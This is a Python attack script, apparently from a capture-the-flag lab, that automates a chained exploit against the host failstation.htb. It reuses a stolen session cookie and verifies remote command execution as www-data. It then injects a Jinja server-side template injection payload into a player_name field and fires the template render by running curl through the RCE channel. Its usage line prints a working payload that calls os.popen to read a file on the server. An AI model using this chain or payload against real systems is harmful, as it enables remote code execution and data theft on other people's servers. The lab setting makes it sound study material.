#!/usr/bin/env python3
# Cadena completa flag de usuario: inyecta payload Jinja (via jinja_inject.py,
# formato FSSV probado) y dispara el render del leaderboard (via lua_exec.py).
# Ejecutar desde Kali con jinja_inject.py y lua_exec.py en la MISMA carpeta.
import sys, os, re, subprocess

class C:
    R = "\033[0m"; BOLD = "\033[1m"; DIM = "\033[2m"
    RED = "\033[91m"; GREEN = "\033[92m"; YELLOW = "\033[93m"; CYAN = "\033[96m"

PLAIN = not sys.stdout.isatty() or os.environ.get("NO_COLOR")
def col(s, c): return s if PLAIN else f"{c}{s}{C.R}"

BANNER = r"""
   ___                 _         ___
  / _ \ _ __ __ _  ___(_)_______ / __|___  _ _ __ _ _
 | |_| | '__/ _` |/ _ \ |_  / _ \ (__| _ \| '_ \ '_|
 |  _  | | | (_| |  __/ |/ /  __/\___| (_) | | | |
 |_| |_|_|  \__,_|\___|_/___\___|     \___/|_| |_|
  AraizCorp Security Research | Authorized testing only
  FailStation JINJARUN - chained SSTI automation
  Did it work for you? Star the repo: https://github.com/araizcorp
"""

def show_banner():
    lines = BANNER.splitlines()
    for line in lines[1:6]:
        print(col(line, C.CYAN))
    print(col(lines[6], C.YELLOW))
    print(col(lines[7], C.BOLD))
    print(col(lines[8], C.GREEN))

def step(msg):
    print(col(f"\n[+] {msg}", C.GREEN))

def main():
    show_banner()
    if len(sys.argv) < 2:
        print(col("Usage: python3 jinja_run.py '<jinja_payload>'", C.YELLOW))
        print(col("Example: python3 jinja_run.py '{{lipsum.__globals__[\"os\"].popen(\"cat /home/fs-leaderboard/user.txt\").read()}}'", C.DIM))
        sys.exit(1)

    payload = sys.argv[1]
    print(col(f"[*] Jinja payload: {payload}", C.CYAN))

    # 1) Verificar que el canal RCE sigue vivo (si esto falla, la cookie expiro)
    step("Checking RCE channel (lua_exec.py 'id') ...")
    r = subprocess.run(["python3", "lua_exec.py", "id"], capture_output=True, text=True)
    if "www-data" not in r.stdout:
        print(col("[!] RCE channel is not returning www-data output.", C.RED))
        print(col("    Check the fs_session cookie in lua_exec.py (renew it via login).", C.YELLOW))
        sys.exit(1)
    print(col("    channel OK (www-data)", C.DIM))

    # 2) Inyectar el payload Jinja en player_name con el formato FSSV probado
    #    jinja_inject apunta por defecto a 127.0.0.1:8081 (valido DENTRO de la victima);
    #    desde Kali hay que dirigirlo al vhost externo via FSN_BASE.
    step("Injecting Jinja payload into player_name (jinja_inject.py) ...")
    # Propagar la COOKIE de lua_exec.py (la misma que acaba de pasar el pre-check)
    cookie = None
    try:
        with open("lua_exec.py") as f:
            m = re.search(r'^COOKIE\s*=\s*"([0-9a-f]+)"', f.read(), re.M)
            cookie = m.group(1) if m else None
    except OSError:
        pass
    env = dict(os.environ, FSN_BASE="http://fsn.failstation.htb")
    if cookie:
        env["FS_SESSION"] = cookie
        print(col(f"    reusing fs_session from lua_exec.py: {cookie[:12]}...", C.DIM))
    r = subprocess.run(["python3", "jinja_inject.py", payload], capture_output=True, text=True, env=env)
    print(col(r.stdout.strip(), C.DIM))
    if '"stored_bytes"' not in r.stdout:
        print(col("[!] Injection was not accepted by fsn - aborting. Response was:", C.RED))
        print(col(r.stdout.strip() or r.stderr.strip(), C.YELLOW))
        print(col("    Tip: 401/expired = renew fs_session (login again); timeout = check VPN/hosts.", C.DIM))
        sys.exit(1)

    # 3) Leer el leaderboard interno para disparar la plantilla (se ejecuta DENTRO via RCE)
    step("Fetching /api/v1/top to trigger the template (curl via RCE) ...")
    subprocess.run(["python3", "lua_exec.py", "curl -sS -m 10 http://127.0.0.1:9000/api/v1/top"], check=True)

    print(col("\n[*] Done - look for the rendered payload in the \"line\" field of the top entry above.", C.CYAN))

if __name__ == "__main__":
    main()
